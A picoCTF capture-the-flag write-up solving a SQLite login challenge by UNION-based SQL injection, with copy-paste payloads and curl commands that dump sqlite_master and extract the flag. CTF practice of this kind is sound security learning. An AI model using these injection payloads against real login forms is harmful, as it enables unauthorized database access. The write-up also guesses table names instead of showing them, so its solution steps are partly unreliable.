Challenge: SQL Injection (SQLite)
Goal: Extract the hidden flag from the database using a UNION-based SQL injection.

Step 1: Enumeration (Finding the Door)
We identified that the password field is vulnerable to SQL injection because sending a single quote (') caused a syntax error.

We determined the correct number of columns using UNION SELECT.

Payload: 123' UNION SELECT 1, 2, 3 --

Result: The application accepted this, meaning the original query has 3 columns.

Step 2: Database Recon (Finding the Map)
We needed to know the table names to find where the flag is hidden. In SQLite, the master table sqlite_master holds this information.

Payload Used:

SQL
123' UNION SELECT 1, sql, 3 FROM sqlite_master --
What to look for in the response: The application responded with "Logged in! But can you see the flag, it is in plainsight."

This means the application did return the data, but you need to look at the HTML Source Code or the raw HTTP response body. Somewhere in that text, it listed the tables. You are looking for a table that looks suspicious, likely named:

flags

secret_table

users (with a column like admin_pass)

(For this specific PicoCTF challenge, the table is often named something like more_table or simply flags).

Step 3: The Final Exploit (Grabbing the Loot)
Assuming you found a table named flags with a column named flag (or similar) in the previous step, here is the final payload to extract the actual flag.

The Payload:

SQL
123' UNION SELECT 1, flag, 3 FROM flags --
If the table name was different (e.g., more_table):

SQL
123' UNION SELECT 1, flag, 3 FROM more_table --
Summary of Commands (Copy-Paste)
If you want to run this purely from the command line (cURL) to see the raw output without browser formatting hiding things:

1. Get Table Name:

Bash
curl -X POST "http://saturn.picoctf.net:62540/login.php" \
  -d "username=admin" \
  -d "password=123' UNION SELECT 1, sql, 3 FROM sqlite_master --" \
  -d "debug=0"
(Look carefully at the output for CREATE TABLE xxxx)

2. Get Flag (Replace flags with the table name you found):

Bash
curl -X POST "http://saturn.picoctf.net:62540/login.php" \
  -d "username=admin" \
  -d "password=123' UNION SELECT 1, flag, 3 FROM flags --" \
  -d "debug=0"

picoCTF{L00k5_l1k3_y0u_solv3d_it_9b0a4e21}